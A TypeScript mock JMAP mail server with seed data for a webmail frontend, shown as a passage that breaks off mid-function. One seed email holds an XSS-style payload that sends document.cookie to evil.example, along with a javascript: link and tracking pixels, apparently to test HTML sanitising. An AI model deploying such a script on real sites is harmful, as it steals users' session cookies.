/**
 * webmail 的 mock：让 /mail 下所有页面在 `npm run dev`（VITE_MOCK=true）下不接后端就能跑通。
 *
 * 它是一个 axios adapter（进程内假服务器，网络面板里看不到请求），所以它**唯一的价值就是替真服务器说话**。
 * 形状按 2026-10-19 在正常模式、完成 bootstrap、有真实邮箱账号的 Stalwart 0.16.26 上实测的结果演，
 * 包括不合理的那部分（`parts:` 被静默忽略、`bodyValues` 恒空、提交级联字段一律被拒）。
 * 此前有几条结论是在一台 bootstrap 中的坏实例上取的（它 `Email/query` 恒 `serverUnavailable`），
 * 那些结论已作废； mock 若演一个「更友好」的服务器，开发态就会把真机上的失败盖住——这正是过去两轮的病根。
 *
 * 正文部件的模型与 create 校验在 ./mockserver/structure.ts（纯逻辑）；这里管状态与路由。
 * 逐条实测形状的出处用 ①..⑪ 标注，与改动说明一一对应。
 *
 * 覆盖：GET /mail/session、GET /mail/accounts、GET /mail/recipients、POST /mail/jmap、
 * POST /mail/blob/:accountId、GET /mail/blob/...、POST /maildomains/:id/check。
 * /maildomains 的列表由 pages/maildomain/maildomain.mock.ts 提供，这里**不重复注册**（固定路径先到先得）。
 * 收件人补全用 /mail/recipients（邮箱台账），不再借框架的 /users（那条要 user:list 权限）。
 */
import { defineMock, genId, mockError } from '@/framework/request/mock'
import type { EmailAddress, Id, JmapRequest, JmapResponse, Mailbox, VacationResponse } from './api'
import { hasKeyword, KW_SEEN } from './keywords'
import {
  bodySearchText,
  container,
  fileLeaf,
  interpretBodyStructure,
  jsonPart,
  numberParts,
  previewOf,
  projectBodies,
  textLeaf,
  wireSize,
  type BlobStore,
  type BodyValueMap,
  type StoredBlob,
  type StoredPart,
  type WireHeaders,
} from './mockserver/structure'

const ACCOUNT_ID = 'acct-nexmail-1'
const BASE = '/api/v1'
const NOW = Date.parse('2026-03-20T09:30:00.000Z')

const iso = (offsetMs: number) => new Date(NOW - offsetMs).toISOString()

/**
 * 落库形式的关键字表：真机实测 Stalwart 把系统关键字存成 `$xxx`（写 `\Seen` 读回 `$seen`），
 * 而且 `Email/set.update.keywords` 是**整体替换**、`mailboxIds` 也是。
 * mock 要是继续按「合并 + 保留 `\Seen`」演，界面在 mock 下一切正常、上真机就变成
 * 「所有信都是未读、点标星会把已读洗掉」——这份 mock 是第二个契约，它得跟着服务器变。
 */
const STORED_FORM: Record<string, string> = {
  '\\Seen': '$seen',
  '\\Flagged': '$flagged',
  '\\Answered': '$answered',
  '\\Forwarded': '$forwarded',
  '\\Draft': '$draft',
}

function storedKeywords(kw: Record<string, boolean | null | undefined> | undefined): Record<string, boolean> {
  const out: Record<string, boolean> = {}
  for (const [name, on] of Object.entries(kw ?? {})) {
    if (on !== true) continue
    out[STORED_FORM[name] ?? name] = true
  }
  return out
}

/** 服务器不认识的 Email/query 筛选条件名——mock 用它把同一堵墙演出来。 */
class UnsupportedFilterError extends Error {
  constructor(readonly filterName: string) {
    super(`unsupportedFilter: ${filterName}`)
  }
}

/**
 * ⑩+ `ifInState` 冲突是**方法层**错误：`["error",{type:"stateMismatch"}]`，
 * 不是躺在 notCreated/notUpdated 里的对象级失败。mock 用这个异常让 dispatch 直接产出 problem。
 */
class StateMismatchError extends Error {
  constructor() {
    super('stateMismatch')
  }
}

/**
 * 【实测 0.16.26】`*\/changes` 的参数错是**方法层** `invalidArguments`，
 * 不是 notFound/空结果。用这个异常让 dispatch 产出 problem。
 */
class InvalidArgumentsError extends Error {
  constructor(description: string) {
    super(description)
  }
}

const MB = {
  inbox: 'mb-inbox',
  sent: 'mb-sent',
  drafts: 'mb-drafts',
  trash: 'mb-trash',
  junk: 'mb-junk',
  archive: 'mb-archive',
  projects: 'mb-projects',
}

const mailboxes: Mailbox[] = [
  { id: MB.inbox, name: 'Inbox', role: 'inbox', sortOrder: 1, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayAddRemoveMailboxToEmail'], isSubscribed: true },
  { id: MB.sent, name: 'Sent', role: 'sent', sortOrder: 2, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayAddRemoveMailboxToEmail'], isSubscribed: true },
  { id: MB.drafts, name: 'Drafts', role: 'drafts', sortOrder: 3, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayAddRemoveMailboxToEmail'], isSubscribed: true },
  { id: MB.archive, name: 'Archive', role: 'archive', sortOrder: 4, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems'], isSubscribed: true },
  { id: MB.junk, name: 'Junk Mail', role: 'junk', sortOrder: 5, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems'], isSubscribed: true },
  { id: MB.trash, name: 'Trash', role: 'trash', sortOrder: 6, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems', 'mayDestroy'], isSubscribed: true },
  { id: MB.projects, name: '项目评审', role: null, parentId: MB.inbox, sortOrder: 7, totalEmails: 0, unreadEmails: 0, totalThreads: 0, unreadThreads: 0, myRights: ['mayReadItems'], isSubscribed: true },
]

const people = {
  me: { name: '我 · 张伟', email: 'zhangwei@nexmail.dev' } as EmailAddress,
  li: { name: '李晓玲', email: 'lixl@nexmail.dev' } as EmailAddress,
  wang: { name: '王芳', email: 'wangfang@nexmail.dev' } as EmailAddress,
  qa: { name: '测试组', email: 'qa@nexmail.dev' } as EmailAddress,
  vendor: { name: 'Stalwart Support', email: 'support@stalwart.example' } as EmailAddress,
  marketing: { name: 'Newsletter', email: 'news@marketing.example' } as EmailAddress,
  external: { name: 'Chen (外部)', email: 'chen@partner.example' } as EmailAddress,
}

/* ------------------------------ blob 存储 ------------------------------ */

/**
 * ⑤+⑨ 正文与附件的本体都存在这里，`download` 路由按 blobId 取它并返回**真的 Blob**。
 * 客户端 api.ts 的 `fetchBlobRaw` 判的是 `data instanceof Blob`，adapter 若回 JSON 对象它就得到 null，
 * 于是 mock 模式下阅读区没有正文——这条是 mock 能不能演通「按部件下载」的关隘。
 */
const blobMap = new Map<string, StoredBlob>()
let blobSeq = 0

/** blobId 长得像真机那样是不透明十六进制串，不是 `blob-<邮件id>-text` 这种可读串 */
const newBlobId = (): string => {
  blobSeq += 1
  const base = BigInt(Date.now()) * 1024n + BigInt(blobSeq)
  return base.toString(16).padStart(24, '0').slice(-24)
}

const blobStore: BlobStore = {
  put: (bytes, type, name = null) => {
    const blobId = newBlobId()
    blobMap.set(blobId, { bytes, type, name })
    return blobId
  },
  lookup: (blobId) => blobMap.get(blobId) ?? null,
}

const encoder = new TextEncoder()

/** 小 PNG（1x1 红点，真实字节）：让内联图在 mock 下也能走完 data: URL 那条路 */
const TINY_PNG = Uint8Array.from(
  atob(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==',
  )
    .split('')
    .map((c) => c.charCodeAt(0)),
)

/** 附件的占位字节：内容是真编的（【编造】），但 size 与 blobId 是真的，部件读回来才有意义 */
const fillerBytes = (size: number): Uint8Array => new Uint8Array(Math.max(0, Math.floor(size)))

/* ------------------------------ 邮件模型 ------------------------------ */

/**
 * 一封邮件在 mock 里「落库」的样子。
 * `fields` 的键就是 JMAP 的属性名（回包时按请求的 properties 逐个取），
 * 三个数组属性（textBody/htmlBody/attachments）由 structure 投映出来，不手写。
 */
interface MockEmail {
  id: Id
  fields: Record<string, unknown>
  structure: StoredPart | null
  textBody: StoredPart[]
  htmlBody: StoredPart[]
  attachmentParts: StoredPart[]
  /** 只在算 size 时用（MIME 里的 boundary，客户端拿不到） */
  boundary: string
}

const newBoundary = (): string => `--=_${newBlobId()}Stalwart`

const mailboxIdsOf = (e: MockEmail): Record<Id, boolean> => (e.fields.mailboxIds as Record<Id, boolean> | undefined) ?? {}
const keywordsOf = (e: MockEmail): Record<string, boolean> => (e.fields.keywords as Record<string, boolean> | undefined) ?? {}
const receivedAtOf = (e: MockEmail): string => String(e.fields.receivedAt ?? '')
/**
 * 【实测 A11】`Email/set.update` 里改得动的只有 `keywords` 与 `mailboxIds`，
 * 下面这些键逐个试过，一律 `notUpdated / invalidProperties`。
 * 一次补丁里出现多个坏键时报哪一个**未观测**（只观测到 bodyStructure+bodyValues 时报 bodyStructure），
 * 所以这张表的顺序就是 mock 的选取顺序：bodyStructure 必须排在 bodyValues 前面。
 */
const UPDATE_BLOCKED = [
  'subject', 'sentAt', 'to', 'cc', 'bcc', 'from', 'replyTo', 'sender',
  'inReplyTo', 'references', 'messageId', 'threadId', 'headers',
  'bodyStructure', 'bodyValues', 'size', 'receivedAt', 'preview', 'hasAttachment',
]

const threadIdOf = (e: MockEmail): string => String(e.fields.threadId ?? e.id)

const addrLine = (list: unknown): string =>
  ((list as EmailAddress[] | undefined) ?? []).map((a) => (a.name ? `${a.name} <${a.email ?? ''}>` : `${a.email ?? ''}`)).join(', ')

/** 头部是**由字段派生**的（【编造】细节：真机回的是原始报文头，这里只保证形状是 `Record<string, string[]>`） */
function buildHeaders(e: MockEmail): Record<string, string[]> {
  const f = e.fields
  const list = (v: unknown): string[] => ((v as EmailAddress[] | undefined) ?? []).map((a) => (a.name ? `${a.name} <${a.email ?? ''}>` : `${a.email ?? ''}`))
  return {
    date: [receivedAtOf(e)],
    from: list(f.from),
    to: list(f.to),
    cc: list(f.cc),
    'message-id': (f.messageId as string[] | undefined) ?? [],
    'in-reply-to': (f.inReplyTo as string[] | undefined) ?? [],
    references: (f.references as string[] | undefined) ?? [],
    subject: f.subject ? [String(f.subject)] : [],
    'mime-version': ['1.0'],
    'content-type': [String(e.structure?.type ?? 'text/plain')],
  }
}

/** 结构变了就重算三个数组属性、size、preview、headers（所有写入路径都走这里） */
function finalize(e: MockEmail): MockEmail {
  const projected = projectBodies(e.structure)
  e.textBody = projected.textBody
  e.htmlBody = projected.htmlBody
  e.attachmentParts = projected.attachments
  const headers: WireHeaders = {
    date: receivedAtOf(e),
    from: addrLine(e.fields.from),
    to: addrLine(e.fields.to),
    subject: String(e.fields.subject ?? ''),
    messageId: ((e.fields.messageId as string[] | undefined) ?? [''])[0].replace(/^<|>$/g, ''),
    boundary: e.boundary,
  }
  e.fields.size = wireSize(e.structure, headers)
  // ⑧ preview 是真属性：值是正文前缀纯文本，由服务器算好（不是 mock 自己造的假摘要）
  e.fields.preview = previewOf(e.structure, blobStore)
  e.fields.headers = buildHeaders(e)
  return e
}

/**
 * `Email/get` 的回包：只回被请求的属性。
 * 【实测⑤】`bodyValues` 永远是**空 map**——三种取法（`fetchBodyValues:true`+1MB、不给 properties 走默认属性集、
 * 显式只请求 textBody+bodyValues）都回 `{}`。正文只在各部件的 blobId 里，得逐个下载。
 * 所以这里绝不再从 bodyValues 给值：给了就是替服务器说假话，会把「阅读区靠下载取正文」这条真路盖掉。
 * 【实测⑧】默认属性集里含 `preview`。
 */
const DEFAULT_EMAIL_PROPS = [
  'id', 'threadId', 'mailboxIds', 'messageId', 'inReplyTo', 'references',
  'from', 'to', 'cc', 'bcc', 'sender', 'replyTo', 'subject', 'receivedAt', 'sentAt',
  'size', 'keywords', 'preview', 'bodyStructure', 'textBody', 'htmlBody', 'attachments', 'bodyValues',
]

function emailJson(e: MockEmail, props: string[]): Record<string, unknown> {
  const out: Record<string, unknown> = {}
  for (const p of props) {
    if (p === 'bodyStructure') {
      // 【实测⑥】外层 multipart 的 partId 是 null
      if (e.structure) out.bodyStructure = jsonPart(e.structure)
      continue
    }
    if (p === 'textBody') {
      out.textBody = e.textBody.map(jsonPart)
      continue
    }
    if (p === 'htmlBody') {
      out.htmlBody = e.htmlBody.map(jsonPart)
      continue
    }
    if (p === 'attachments') {
      // 【实测③】只有带 Content-Disposition 的部件才算附件
      out.attachments = e.attachmentParts.map(jsonPart)
      continue
    }
    if (p === 'bodyValues') {
      out.bodyValues = {}
      continue
    }
    if (p in e.fields) out[p] = e.fields[p]
    else if (p === 'id') out.id = e.id
  }
  out.id = e.id
  return out
}

/* ------------------------------ 种子数据 ------------------------------ */

interface SeedAttachment {
  type: string
  name: string
  size: number
  /** 显式不给 disposition 时读回来就是 null（【实测③】）；默认按真机附件的样子给 attachment */
  disposition?: string | null
  cid?: string
  png?: boolean
  /** 给了真实文本就存它（让文本附件预览有内容可看），否则按 size 给零字节占位 */
  text?: string
}

function seedEmail(o: {
  id: Id
  thread: Id
  box: Id
  from: EmailAddress
  to: EmailAddress[]
  cc?: EmailAddress[]
  subject: string
  agoMin: number
  /** 不给 text 就是「没有纯文本侧」；只给 html ⇒ 触发【实测⑦】 */
  text?: string
  html?: string
  seen?: boolean
  flagged?: boolean
  answered?: boolean
  inReplyTo?: string[]
  refs?: string[]
  attachments?: SeedAttachment[]
  inline?: SeedAttachment[]
  /** 【实测③】故意留一条只给 name、没写 disposition 的部件：它读回来 disposition 是 null 且不进 attachments */
  bareParts?: SeedAttachment[]
}): MockEmail {
  const at = iso(o.agoMin * 60_000)
  const leaves: StoredPart[] = []
  if (o.text !== undefined) leaves.push(textLeaf('text/plain', o.text, blobStore))
  if (o.html !== undefined) leaves.push(textLeaf('text/html', o.html, blobStore))
  const filePart = (a: SeedAttachment, fallbackDisposition: string | null): StoredPart =>
    fileLeaf(
      {
        bytes: a.png ? TINY_PNG : a.text !== undefined ? encoder.encode(a.text) : fillerBytes(a.size),
        type: a.type,
        name: a.name,
        cid: a.cid,
        disposition: a.disposition === undefined ? fallbackDisposition : a.disposition,
      },
      blobStore,
    )
  const files = [
    ...(o.attachments ?? []).map((a) => filePart(a, 'attachment')),
    ...(o.inline ?? []).map((a) => filePart(a, 'inline')),
    ...(o.bareParts ?? []).map((a) => filePart(a, null)),
  ]
  const all = [...leaves, ...files]
  let structure: StoredPart | null
  if (all.length === 0) structure = null
  else if (all.length === 1) structure = all[0]
  else if (files.length === 0) structure = container('multipart/alternative', leaves)
  else {
    const inner: StoredPart = leaves.length === 1 ? leaves[0] : container('multipart/alternative', leaves)
    structure = container('multipart/mixed', leaves.length ? [inner, ...files] : files)
  }
  numberParts(structure)

  const e: MockEmail = {
    id: o.id,
    boundary: newBoundary(),
    structure,
    textBody: [],
    htmlBody: [],
    attachmentParts: [],
    fields: {
      threadId: o.thread,
      mailboxIds: { [o.box]: true },
      messageId: [`<${o.id}@nexmail.dev>`],
      inReplyTo: o.inReplyTo ?? [],
      references: o.refs ?? [],
      from: [o.from],
      to: o.to,
      cc: o.cc ?? [],
      bcc: [],
      sender: [],
      replyTo: [],
      subject: o.subject,
      receivedAt: at,
      sentAt: at,
      keywords: storedKeywords({ '\\Seen': o.seen !== false, '\\Flagged': !!o.flagged, ...(o.answered ? { '\\Answered': true } : {}) }),
    },
  }
  return finalize(e)
}

const TRACKING_PX = 'https://track.marketing.example/open?msg=7712&u=zhangwei'

let emails: MockEmail[] = [
  seedEmail({
    id: 'em-1001',
    thread: 'th-9001',
    box: MB.inbox,
    from: people.li,
    to: [people.me],
    cc: [people.wang],
    subject: 'Q1 版本排期确认',
    agoMin: 70,
    seen: false,
    text: '张伟你好，\n\n附件是 Q1 的排期表，麻烦在周五前确认。\n\n—— 晓玲',
    html: '<p>张伟你好，</p><p>附件是 <b>Q1 的排期表</b>，麻烦在<b>周五前</b>确认。</p><p>—— 晓玲</p>',
    attachments: [
      { type: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', name: 'Q1-plan.xlsx', size: 48_213 },
      // 图片附件用于预览通路（inline 的 banner 不算附件，不会出现在附件区）
      { type: 'image/png', name: '排期示意图.png', size: TINY_PNG.length, png: true },
    ],
  }),
  seedEmail({
    id: 'em-1002',
    thread: 'th-9001',
    box: MB.inbox,
    from: people.me,
    to: [people.li],
    subject: 'Re: Q1 版本排期确认',
    agoMin: 45,
    inReplyTo: ['<em-1001@nexmail.dev>'],
    refs: ['<em-1001@nexmail.dev>'],
    text: '收到，我看下模块三的时间点。',
    html: '<div>收到，我看下模块三的时间点。</div><blockquote style="color:#666">晓玲 写道：附件是 Q1 的排期表……</blockquote>',
  }),
  seedEmail({
    id: 'em-1003',
    thread: 'th-9001',
    box: MB.inbox,
    from: people.wang,
    to: [people.me, people.li],
    subject: 'Re: Q1 版本排期确认',
    agoMin: 20,
    flagged: true,
    answered: true,
    inReplyTo: ['<em-1002@nexmail.dev>'],
    refs: ['<em-1001@nexmail.dev>', '<em-1002@nexmail.dev>'],
    text: '模块三建议顺延一周，测试组人力不够。',
    html: '<p>模块三建议<b>顺延一周</b>，测试组人力不够。</p><img src="' + TRACKING_PX + '" alt="">',
  }),
  seedEmail({
    id: 'em-1004',
    thread: 'th-9002',
    box: MB.inbox,
    from: people.vendor,
    to: [people.me],
    subject: 'Your JMAP server report (March)',
    agoMin: 130,
    seen: false,
    // 【实测⑦】整封只有一个 text/html 叶子部件：服务器会把同一个部件同时放进 textBody 和 htmlBody
    html:
      '<h2>Monthly report</h2><p>Your server ran for <span style="color:crimson">30 days</span> without errors.</p>' +
      '<p><a href="https://stalwart.example/report">View details</a></p>',
  }),
  seedEmail({
    id: 'em-1005',
    thread: 'th-9003',
    box: MB.inbox,
    from: people.marketing,
    to: [people.me],
    subject: '【推广】五分钟学会邮件自动化',
    agoMin: 200,
    seen: false,
    // html-only（同上，触发【实测⑦】），并带一张内联图（显式 disposition:inline + cid 才会出头）
    html:
      '<div style="position:fixed;inset:0"><img src="' + TRACKING_PX + '" alt="px"><a href="javascript:alert(1)">立即查看</a></div>' +
      '<img src="cid:banner1" alt="banner" width="160" height="160">' +
      '<iframe src="https://evil.example/track"></iframe><script>fetch("https://evil.example/steal?c="+document.cookie)</script>',
    inline: [{ type: 'image/png', name: 'banner.png', size: TINY_PNG.length, cid: 'banner1', png: true }],
  }),
  seedEmail({
    id: 'em-1006',
    thread: 'th-9004',
    box: MB.projects,
    from: people.external,
    to: [people.me],
    subject: '外部合作方：接口联调时间',
    agoMin: 300,
    text: '下周二上午 10 点联调，麻烦准备测试账号。',
    html: '<p>下周二上午 10 点联调，麻烦准备<b>测试账号</b>。</p>',
    attachments: [
      { type: 'application/pdf', name: 'api-spec.pdf', size: 231_004 },
      // 有名字的 text 附件：旧界面按 text/* 一律过滤，这条让回归看得见
      { type: 'text/plain', name: '联调说明.txt', size: 0, text: '下周二上午 10 点联调。\n请准备测试账号。' },
      { type: 'image/png', name: '拓扑图.png', size: TINY_PNG.length, png: true },
    ],
    // 【实测③】只给 name、没写 disposition 的部件：读回 disposition=null，也不进 attachments
    bareParts: [{ type: 'application/octet-stream', name: 'notes.bin', size: 128 }],
  }),
  seedEmail({
    id: 'em-1007',
    thread: 'th-9004',
    box: MB.projects,
    from: people.qa,
    to: [people.me],
    subject: 'Re: 外部合作方：接口联调时间',
    agoMin: 320,
    inReplyTo: ['<em-1006@nexmail.dev>'],
    refs: ['<em-1006@nexmail.dev>'],
    // 只给纯文本 ⇒ 阅读区走 text/plain 分支（不进 iframe）
    text: '测试账号我来准备。',
  }),
  seedEmail({
    id: 'em-1008',
    thread: 'th-9005',
    box: MB.inbox,
    from: { name: 'IT 帮助台', email: 'helpdesk@nexmail.dev' },
    to: [people.me],
    subject: '邮件客户端需要更新口令',
    agoMin: 500,
    text: '社区版每个邮箱只有一把口令：在后台「邮箱账号」页重置口令后，请在所有客户端里换成新口令。',
    html: '<p>社区版每个邮箱只有一把口令：在后台<b>「邮箱账号」</b>页重置口令后，请在所有客户端里换成新口令。</p>',
  }),
  seedEmail({
    id: 'em-1009',
    thread: 'th-9006',
    box: MB.inbox,
    from: { name: '安全告警', email: 'noreply@alert.nexmail.dev' },
    to: [people.me],
    subject: '【告警】DKIM DNSKEY 解析超时',
    agoMin: 900,
    seen: false,
    text: 'selector=mx 的 DKIM 记录在 5 秒内没有解析结果。',
    html: '<p>selector=<code>mx</code> 的 DKIM 记录在 5 秒内没有解析结果。</p>',
  }),
  seedEmail({
    id: 'em-1010',
    thread: 'th-9007',
    box: MB.inbox,
    from: people.li,
    to: [people.me],
    subject: '',
    agoMin: 1_500,
    seen: false,
    text: '（无主题的一条留言）',
    html: '<p>（无主题的一条留言）</p>',
  }),
  seedEmail({
    id: 'em-2001',
    thread: 'th-8001',
    box: MB.sent,
    from: people.me,
    to: [people.li],
    subject: '本周三评审材料',
    agoMin: 180,
    text: '材料见附件。',
    html: '<p>材料见附件。</p>',
    attachments: [{ type: 'application/pdf', name: 'review.pdf', size: 120_400 }],
  }),
  seedEmail({
    id: 'em-2002',
    thread: 'th-8002',
    box: MB.sent,
    from: people.me,
    to: [people.external],
    subject: 'Re: 外部合作方：接口联调时间',
    agoMin: 260,
    text: '好的，周二 10 点。',
    html: '<p>好的，周二 10 点。</p>',
    inReplyTo: ['<em-1006@nexmail.dev>'],
    refs: ['<em-1006@nexmail.dev>'],
  }),
  seedEmail({
    id: 'em-3001',
    thread: 'th-7001',
    box: MB.drafts,
    from: people.me,
    to: [people.wang],
    subject: '草稿：关于测试人力',
    agoMin: 90,
    text: '（还没写完）',
    html: '<p>（还没写完）</p>',
    seen: true,
  }),
  seedEmail({
    id: 'em-4001',
    thread: 'th-6001',
    box: MB.trash,
    from: people.marketing,
    to: [people.me],
    subject: '限时优惠',
    agoMin: 4_000,
    text: '已在垃圾邮件里',
    html: '<p>已在垃圾邮件里</p><img src="https://track.marketing.example/px.gif" alt="">',
  }),
  seedEmail({
    id: 'em-5001',
    thread: 'th-5001',
    box: MB.archive,
    from: people.vendor,
    to: [people.me],
    subject: '归档：二月上线记录',
    agoMin: 8_000,
    text: '二月共发布 4 次，无回滚。',
    html: '<p>二月共发布 4 次，无回滚。</p>',
  }),
]

// 实测 Stalwart 0.16.26：休假回复是**单对象**，id 固定是 `singleton`（不是 'vacation'），
// 字段只有 isEnabled/fromDate/toDate/subject/textBody/htmlBody（没有 fromName，也没有 days）。
let vacation: VacationResponse = {
  id: 'singleton',
  isEnabled: false,
  fromDate: null,
  toDate: null,
  subject: '不在办公室',
  textBody: '我目前正在休假，回来后尽快回复。',
}

/* ---- 日历（三期）：形状照 2026-10-21 实测：Event 的 @type、calendarIds 映射、
   start 是墙上时间、duration 是 ISO 8601、重复规则字段名是单数 recurrenceRule ---- */
const CALENDAR_ID = 'cal-default'
let calendarSeq = 0
const calendarEvents: Array<Record<string, unknown>> = []
function seedCalendarEvent() {
  const d = new Date()
  d.setDate(d.getDate() + 1)
  d.setHours(10, 0, 0, 0)
  const p = (n: number) => String(n).padStart(2, '0')
  calendarEvents.push({
    id: `ce-${(calendarSeq += 1)}`,
    uid: `uid-${calendarSeq}`,
    '@type': 'Event',
    calendarIds: { [CALENDAR_ID]: true },
    title: '周会',
    start: `${d.getFullYear()}-${p(d.getMonth() + 1)}-${p(d.getDate())}T10:00:00`,
    duration: 'PT1H',
    timeZone: 'Asia/Shanghai',
  })
}
seedCalendarEvent()

let stateSeq = 0
const nextState = () => `s${(stateSeq += 1)}`
let mailboxesState = nextState()
let emailState = nextState()
/** EmailSubmission 有自己的一条 state，不与 Email 共用 */
let submissionState = nextState()

/* ---------------------------- JMAP 方法分发 ---------------------------- */

function methodError(type: string, status = 400): Record<string, unknown> {
  return { type, status }
}

/**
 * 按当前 emails 重算每个邮箱的 totalEmails/unreadEmails。
 * 【为什么要有这个】真机的这两个计数是服务器维护的，而 mock 以前写死 0 且没人更新：
 * 于是界面上「连同里面的 N 封邮件会一起消失」在本地永远是 0 封，
 * 那句提示就成了只有 mock 会说谎的话。计数在读取时重算，保证任何写法都不会漏更新。
 */
function recountMailboxes() {
  for (const mb of mailboxes) {
    const inHere = emails.filter((e) => mailboxIdsOf(e)[mb.id] === true)
    mb.totalEmails = inHere.length
    mb.unreadEmails = inHere.filter((e) => {
      const kw = (e.fields.keywords as Record<string, boolean> | undefined) ?? {}
      return !(kw['$seen'] === true || kw['\\Seen'] === true)
    }).length
  }
}

/**
 * 按真机规则演 `Email/changes` 与 `Mailbox/changes` 的 sinceState（2026-10-19 实测）：
 * · 该键**出现且为 null** → `invalidArguments`「invalid type: null, expected a borrowed string」
 * · 值为 `"init"`、`""` 等非发过的 token → `invalidArguments`「invalid JMAP State」
 * · 该键**整个省略** → 全量基线：已有 id 一律列进 `created`
 * mock 的 state token 形如 `s7`，所以用 `/^s\d+$/` 当"发过的 state"判据。
 * 少了这三条，客户端第一帧带 null 的写法在 mock 里能跑、在真机上必红。
 */
function changesOf(accountId: Id, args: Record<string, unknown>, current: string, allIds: Id[]): Record<string, unknown> {
  if (Object.prototype.hasOwnProperty.call(args, 'sinceState')) {
    const since = args.sinceState
    if (since === null) throw new InvalidArgumentsError('invalid type: null, expected a borrowed string')
    if (typeof since !== 'string' || !/^s\d+$/.test(since)) throw new InvalidArgumentsError('invalid JMAP State')
    return { accountId, oldState: since, newState: current, hasMoreChanges: false, created: [], updated: [], destroyed: [] }
  }
  return { accountId, oldState: 's0', newState: current, hasMoreChanges: false, created: allIds, updated: [], destroyed: [] }
}

/**
 * 同一次 HTTP 请求里的 creation-id 映射（`Email/set.create` 的别名 → 真实 id）。
 * 只在**本批次**有效：JMAP 的 `#别名` 引用本来就只在一个 Request Object 内成立，
 * 存成模块级全局会让「上一次请求的别名」被下一次误解析，mock 就成了真机做不到的样子。
 */
type Batch = Record<string, Id>

function dispatch(method: string, args: Record<string, unknown>, batch: Batch): Record<string, unknown> {
  const accountId = String(args.accountId ?? ACCOUNT_ID)
  if (accountId !== ACCOUNT_ID) return methodError('urn:ietf:params:jmap:core:wouldNotBeDoableToString')

  switch (method) {
    case 'Mailbox/get': {
      recountMailboxes()
      const props = (args.properties as string[] | undefined) ?? ['id', 'name', 'role', 'parentId', 'sortOrder', 'totalEmails', 'unreadEmails']
      refreshCounters()
      return {
        accountId,
        state: mailboxesState,
        list: mailboxes.map((mb) => {
          const src = mb as unknown as Record<string, unknown>
          const o: Record<string, unknown> = { id: mb.id }
          for (const p of props) if (p in src) o[p] = src[p]
          return o
        }),
        notFound: [],
      }
    }
    case 'Mailbox/changes': {
      return changesOf(accountId, args, mailboxesState, mailboxes.map((mb) => mb.id))
    }
    case 'Mailbox/query': {
      const filter = (args.filter ?? {}) as Record<string, unknown>
      let list = mailboxes.slice()
      if (filter.role) list = list.filter((mb) => mb.role === filter.role)
      if (filter.name) list = list.filter((mb) => mb.name.toLowerCase().includes(String(filter.name).toLowerCase()))
      if (filter.parentId) list = list.filter((mb) => mb.parentId === filter.parentId)
      return { accountId, queryState: mailboxesState, total: list.length, position: 0, ids: list.map((mb) => mb.id), canCalculateUpdatesFromResult: false }
    }
    case 'Mailbox/set': {
      recountMailboxes()
      // 实测：顶层 `updateEmails` 服务器**根本不认**，照旧回 ok 且 oldState==newState、
      // 一封都没动。mock 必须演成一样，否则「移动」这种写法在本地永远测不出问题。
      const ignoredTopLevel = args.updateEmails as Record<string, Id[]> | undefined
      const update = args.update as Record<string, Record<string, unknown>> | undefined
      const notUpdated: Record<string, unknown> = {}
      // 【实测】改成功的邮箱记在 `updated:{<id>:null}` 里——值是 null 但键必须在。
      // 这里以前恒回 `updated:{}`，于是客户端按"成功键里有没有我改的那个 id"判定时
      // 会把一次真的改名读成失败（jmap/missing-updated-entry），本地永远练不到改名。
      const updated: Record<string, unknown> = {}
      if (update) {
        for (const [id, patch] of Object.entries(update)) {
          const mb = mailboxes.find((x) => x.id === id)
          if (!mb) continue
          // 这三个级联属性真机一律拒（invalidProperties，键在 notUpdated 里、按邮箱 id 键）
          const bad = ['updateEmails', 'addEmails', 'removeEmails'].filter((k) => patch[k] !== undefined)
          if (bad.length > 0) {
            notUpdated[id] = { type: 'invalidProperties', description: 'Invalid property or value.', properties: bad }
            const rest = { ...patch }
            for (const k of bad) delete rest[k]
            if (Object.keys(rest).length > 0) Object.assign(mb, rest)
            continue
          }
          Object.assign(mb, patch)
          updated[id] = null
        }
        mailboxesState = nextState()
      }
      if (ignoredTopLevel) {
        return { accountId, oldState: mailboxesState, newState: mailboxesState, created: {}, updated: {}, destroyed: [], notCreated: {}, notDestroyed: {} }
      }
      const created: Record<string, unknown> = {}
      const notCreated: Record<string, unknown> = {}
      const create = args.create as Record<string, Record<string, unknown>> | undefined
      if (create) {
        // 【实测 0.16.26】parentId 认两种写法：真邮箱 id 与**同批别名** `#localId`。
        // mock 要是不解析别名，本地就永远练不出「父子同批创建」这条真实路径。
        const aliasToId: Record<string, string> = {}
        for (const [cid, body] of Object.entries(create)) {
          const rawParent = typeof body.parentId === 'string' ? body.parentId : null
          const parentId: Id | null = rawParent?.startsWith('#') ? aliasToId[rawParent.slice(1)] ?? null : rawParent
          if (parentId != null && !mailboxes.some((mb) => mb.id === parentId)) {
            // 父级不存在不许当建成功：记在 notCreated 里（上游的键名我没实测过，
            // 这里只保证「不会谎报成功」，具体 type 留给真机闸去钉）
            notCreated[cid] = { type: 'invalidProperties', description: 'Parent mailbox not found.', properties: ['parentId'] }
            continue
          }
          const id = `mb-${genId().slice(-8)}`
          mailboxes.push({ ...(body as unknown as Mailbox), id, parentId, totalEmails: 0, unreadEmails: 0 })
          created[cid] = { id }
          aliasToId[cid] = id
        }
        mailboxesState = nextState()
      }
      const destroyed: Id[] = []
      const notDestroyed: Record<string, unknown> = {}
      for (const id of (args.destroy as Id[] | undefined) ?? []) {
        const mb = mailboxes.find((x) => x.id === id)
        if (!mb) {
          notDestroyed[id] = { type: 'notFound', description: 'Mailbox not found.' }
          continue
        }
        // 【实测】有子级就拒，**同一批里先删掉的子级也救不了它**（真机同一批：子级进了 destroyed、
        // 父级仍回 mailboxHasChild）。所以这里的判定看的是"当前 mailboxes 里还有没有孩子"，
